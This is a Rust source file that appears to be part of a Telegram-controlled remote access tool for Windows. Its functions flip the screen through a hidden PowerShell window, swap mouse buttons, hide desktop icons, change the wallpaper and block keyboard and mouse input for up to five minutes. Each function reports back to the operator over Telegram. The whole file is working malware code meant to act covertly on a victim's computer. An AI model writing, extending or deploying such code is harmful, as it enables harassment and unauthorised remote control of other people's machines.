use std::process::Command;
use reqwest::blocking::Client;
use crate::telegram::send_message;
use windows::Win32::UI::WindowsAndMessaging::*;
use windows::Win32::UI::Input::KeyboardAndMouse::BlockInput;
use windows::core::PCSTR;

// #2: flip screen 180°
pub fn screen_flip(client: &Client) {
    let ps = r#"
 $sig = '[DllImport("user32.dll")] public static extern int ChangeDisplaySettings(ref byte[] d, int f);'
 $t = Add-Type -Member $sig -Name D -PassThru -Language CSharp
 $m = New-Object byte[] 220
[BitConverter]::WriteInt16($m,68,220)
[BitConverter]::WriteInt32($m,72,0x80)
[BitConverter]::WriteInt32($m,76,2)
 $t::ChangeDisplaySettings([ref]$m,0)
"#;
    let _ = Command::new("powershell").args(["-WindowStyle","Hidden","-NoProfile","-Command", ps]).spawn();
    send_message(client, "<b>Screen</b>\n<pre>flipped 180 degrees</pre>");
}

// #3: swap mouse buttons — SystemParametersInfoW with newtype wraps
pub fn swap_mouse(client: &Client) {
    unsafe {
        let _ = SystemParametersInfoW(
            SYSTEM_PARAMETERS_INFO_ACTION(0x0021),
            1,
            None,
            SYSTEM_PARAMETERS_INFO_UPDATE_FLAGS(0),
        );
    }
    send_message(client, "<b>Mouse</b>\n<pre>buttons swapped</pre>");
}

// #6: hide desktop icons — FindWindowA returns HWND directly (not Result)
pub fn hide_desktop(client: &Client) {
    unsafe {
        let progman = FindWindowA(PCSTR(b"Progman\0".as_ptr()), PCSTR::null());
        if !progman.is_invalid() {
            let defview = FindWindowExA(progman, None, PCSTR(b"SHELLDLL_DefView\0".as_ptr()), PCSTR::null());
            if !defview.is_invalid() {
                let list = FindWindowExA(defview, None, PCSTR(b"SysListView32\0".as_ptr()), PCSTR::null());
                if !list.is_invalid() {
                    let _ = ShowWindow(list, SW_HIDE);
                }
            }
        }
    }
    send_message(client, "<b>Desktop</b>\n<pre>icons hidden</pre>");
}

// #7: change wallpaper — pvparam expects *mut not *const
pub fn set_wallpaper(client: &Client, path: &str) {
    if path.is_empty() {
        return send_message(client, "<b>Error</b>\n<pre>Usage: #wallpaper &lt;path&gt;</pre>");
    }
    let path_w: Vec<u16> = path.encode_utf16().chain(std::iter::once(0)).collect();
    unsafe {
        let _ = SystemParametersInfoW(
            SYSTEM_PARAMETERS_INFO_ACTION(0x0014),
            0,
            Some(path_w.as_ptr() as *mut _),
            SYSTEM_PARAMETERS_INFO_UPDATE_FLAGS(0x01 | 0x02),
        );
    }
    send_message(client, &format!("<b>Wallpaper</b>\n<pre>set to {}</pre>", path));
}

// #8: block input for N seconds
pub fn block_input(client: &Client, args: &str) {
    let secs: u64 = args.parse().unwrap_or(10);
    if secs > 300 {
        return send_message(client, "<b>Error</b>\n<pre>max 300 seconds</pre>");
    }
    unsafe {
        if BlockInput(true).is_err() {
            return send_message(client, "<b>Error</b>\n<pre>BlockInput failed (needs admin)</pre>");
        }
    }
    let msg = format!("<b>Input blocked</b>\n<pre>for {} seconds</pre>", secs);
    send_message(client, &msg);
    std::thread::spawn(move || {
        std::thread::sleep(std::time::Duration::from_secs(secs));
        unsafe { let _ = BlockInput(false); }
    });
}
